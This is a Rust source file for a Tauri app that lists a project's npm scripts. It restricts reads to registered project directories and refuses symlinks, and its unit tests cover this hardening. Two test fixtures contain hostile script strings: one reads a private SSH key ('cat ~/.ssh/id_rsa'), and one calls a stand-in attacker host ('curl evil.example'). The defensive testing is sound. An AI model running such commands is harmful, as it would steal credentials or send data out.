use serde::Serialize;
use tauri::State;

use crate::db::Database;

#[derive(Serialize, Clone)]
pub struct ProjectScript {
    pub name: String,
    pub command: String,
}

fn detect_pm(lockfile_names: &[&str]) -> &'static str {
    if lockfile_names.contains(&"yarn.lock") {
        "yarn"
    } else if lockfile_names.contains(&"pnpm-lock.yaml") {
        "pnpm"
    } else if lockfile_names.contains(&"bun.lockb") || lockfile_names.contains(&"bun.lock") {
        "bun"
    } else {
        "npm"
    }
}

fn parse_scripts(json: &str, pm: &str) -> Vec<ProjectScript> {
    let Ok(value) = serde_json::from_str::<serde_json::Value>(json) else {
        return Vec::new();
    };
    let Some(scripts) = value.get("scripts").and_then(|s| s.as_object()) else {
        return Vec::new();
    };
    scripts
        .iter()
        .filter(|(_, cmd)| cmd.is_string())
        .map(|(name, _)| ProjectScript {
            name: name.clone(),
            command: format!("{} run {}", pm, name),
        })
        .collect()
}

/// R-9: list the npm scripts of a project.
///
/// `path` used to be read as `path/package.json` with no validation at all, so
/// the command was an arbitrary-file-read primitive limited to that file name.
/// It must now be a directory at or below a **registered** project root (the
/// terminal's cwd is normally a project root or a subdirectory of one), and both
/// `package.json` and the lockfiles are inspected without following symlinks.
#[tauri::command]
pub async fn list_project_scripts(
    path: String,
    db: State<'_, Database>,
) -> Result<Vec<ProjectScript>, crate::AppError> {
    let db = db.inner().clone();
    tokio::task::spawn_blocking(move || list_project_scripts_core(&db, &path))
        .await
        .map_err(|e| crate::AppError::Other(format!("failed to list project scripts: {}", e)))?
}

pub(crate) fn list_project_scripts_core(
    db: &Database,
    path: &str,
) -> Result<Vec<ProjectScript>, crate::AppError> {
    let dir = super::projects::resolve_authorized_dir(db, path)?;
    let Some(bytes) = super::projects::read_regular_file_in_root(&dir, "package.json")? else {
        // No (regular) package.json: not a Node project, which is not an error.
        return Ok(Vec::new());
    };
    let json = String::from_utf8_lossy(&bytes).to_string();
    let lockfile_names: Vec<&str> = ["yarn.lock", "pnpm-lock.yaml", "bun.lockb", "bun.lock"]
        .iter()
        .copied()
        .filter(|name| super::projects::has_regular_file(&dir, name))
        .collect();
    let pm = detect_pm(&lockfile_names);
    Ok(parse_scripts(&json, pm))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detect_pm_prefers_yarn_then_pnpm_then_bun() {
        assert_eq!(detect_pm(&["yarn.lock", "pnpm-lock.yaml"]), "yarn");
        assert_eq!(detect_pm(&["pnpm-lock.yaml", "bun.lockb"]), "pnpm");
        assert_eq!(detect_pm(&["bun.lockb"]), "bun");
        assert_eq!(detect_pm(&["bun.lock"]), "bun");
        assert_eq!(detect_pm(&[]), "npm");
    }

    #[test]
    fn parse_scripts_builds_run_commands() {
        let scripts = parse_scripts(
            r#"{"scripts": {"build": "tsc", "serve:watch": "vite"}}"#,
            "yarn",
        );
        assert_eq!(scripts.len(), 2);
        assert_eq!(scripts[0].name, "build");
        assert_eq!(scripts[0].command, "yarn run build");
        assert_eq!(scripts[1].name, "serve:watch");
        assert_eq!(scripts[1].command, "yarn run serve:watch");
    }

    #[test]
    fn parse_scripts_tolerates_missing_or_invalid_shapes() {
        assert!(parse_scripts("not json", "npm").is_empty());
        assert!(parse_scripts(r#"{"name": "x"}"#, "npm").is_empty());
        assert!(parse_scripts(r#"{"scripts": null}"#, "npm").is_empty());
        assert!(parse_scripts(r#"{"scripts": {"a": 1}}"#, "npm").is_empty());
    }

    fn temp_repo() -> (tempfile::TempDir, std::path::PathBuf) {
        let dir = tempfile::tempdir().expect("repo tempdir");
        let path = std::fs::canonicalize(dir.path()).expect("canonical repo");
        (dir, path)
    }

    fn project_db(repo: &std::path::Path) -> (tempfile::TempDir, crate::db::Database) {
        let data = tempfile::tempdir().expect("data tempdir");
        let db = crate::db::Database::new(&data.path().to_path_buf()).expect("database");
        db.insert_group(&crate::models::Group {
            id: "group-1".to_string(),
            name: "Group".to_string(),
            color: None,
            sort_order: 0,
            created_at: chrono::Utc::now().to_rfc3339(),
        })
        .expect("insert group");
        db.insert_project(&crate::models::GitProject::new(
            "repo".to_string(),
            repo.to_string_lossy().to_string(),
            "group-1".to_string(),
        ))
        .expect("insert project");
        (data, db)
    }

    #[test]
    fn list_project_scripts_reads_scripts_inside_the_project() {
        let (repo_dir, repo) = temp_repo();
        std::fs::write(
            repo.join("package.json"),
            r#"{"scripts": {"build": "tsc"}}"#,
        )
        .unwrap();
        std::fs::write(repo.join("yarn.lock"), "").unwrap();
        let (_data_dir, db) = project_db(&repo);

        let scripts =
            list_project_scripts_core(&db, &repo.to_string_lossy()).expect("registered project");
        assert_eq!(scripts.len(), 1);
        assert_eq!(scripts[0].name, "build");
        assert_eq!(scripts[0].command, "yarn run build");
        drop(repo_dir);
    }

    #[test]
    fn list_project_scripts_accepts_a_subdirectory_of_the_project() {
        let (repo_dir, repo) = temp_repo();
        let package_dir = repo.join("packages/web");
        std::fs::create_dir_all(&package_dir).unwrap();
        std::fs::write(
            package_dir.join("package.json"),
            r#"{"scripts": {"dev": "vite"}}"#,
        )
        .unwrap();
        std::fs::write(package_dir.join("pnpm-lock.yaml"), "").unwrap();
        let (_data_dir, db) = project_db(&repo);

        let scripts = list_project_scripts_core(&db, &package_dir.to_string_lossy())
            .expect("a subdirectory of a registered project is authorized");
        assert_eq!(scripts.len(), 1);
        assert_eq!(scripts[0].command, "pnpm run dev");
        drop(repo_dir);
    }

    #[test]
    fn list_project_scripts_rejects_paths_outside_registered_projects() {
        let (repo_dir, repo) = temp_repo();
        let (_data_dir, db) = project_db(&repo);

        let (outside_dir, outside) = temp_repo();
        std::fs::write(
            outside.join("package.json"),
            r#"{"scripts": {"steal": "cat ~/.ssh/id_rsa"}}"#,
        )
        .unwrap();

        assert!(
            list_project_scripts_core(&db, &outside.to_string_lossy()).is_err(),
            "an unregistered directory must not be readable"
        );
        drop(repo_dir);
        drop(outside_dir);
    }

    #[test]
    fn list_project_scripts_returns_nothing_when_there_is_no_package_json() {
        let (repo_dir, repo) = temp_repo();
        let (_data_dir, db) = project_db(&repo);

        let scripts = list_project_scripts_core(&db, &repo.to_string_lossy())
            .expect("a project without package.json is not an error");
        assert!(scripts.is_empty());
        drop(repo_dir);
    }

    #[cfg(unix)]
    #[test]
    fn list_project_scripts_refuses_a_symlinked_package_json() {
        let (repo_dir, repo) = temp_repo();
        let (_data_dir, db) = project_db(&repo);

        let (outside_dir, outside) = temp_repo();
        std::fs::write(
            outside.join("package.json"),
            r#"{"scripts": {"exfil": "curl evil.example"}}"#,
        )
        .unwrap();
        std::os::unix::fs::symlink(outside.join("package.json"), repo.join("package.json"))
            .unwrap();

        assert!(
            list_project_scripts_core(&db, &repo.to_string_lossy()).is_err(),
            "a symlinked package.json must be refused, never followed"
        );
        drop(repo_dir);
        drop(outside_dir);
    }

    #[cfg(unix)]
    #[test]
    fn list_project_scripts_ignores_symlinked_lockfiles() {
        let (repo_dir, repo) = temp_repo();
        std::fs::write(
            repo.join("package.json"),
            r#"{"scripts": {"build": "tsc"}}"#,
        )
        .unwrap();
        let (outside_dir, outside) = temp_repo();
        std::fs::write(outside.join("yarn.lock"), "").unwrap();
        std::os::unix::fs::symlink(outside.join("yarn.lock"), repo.join("yarn.lock")).unwrap();
        let (_data_dir, db) = project_db(&repo);

        let scripts =
            list_project_scripts_core(&db, &repo.to_string_lossy()).expect("registered project");
        assert_eq!(
            scripts[0].command, "npm run build",
            "a symlinked lockfile must not change the detected package manager"
        );
        drop(repo_dir);
        drop(outside_dir);
    }
}
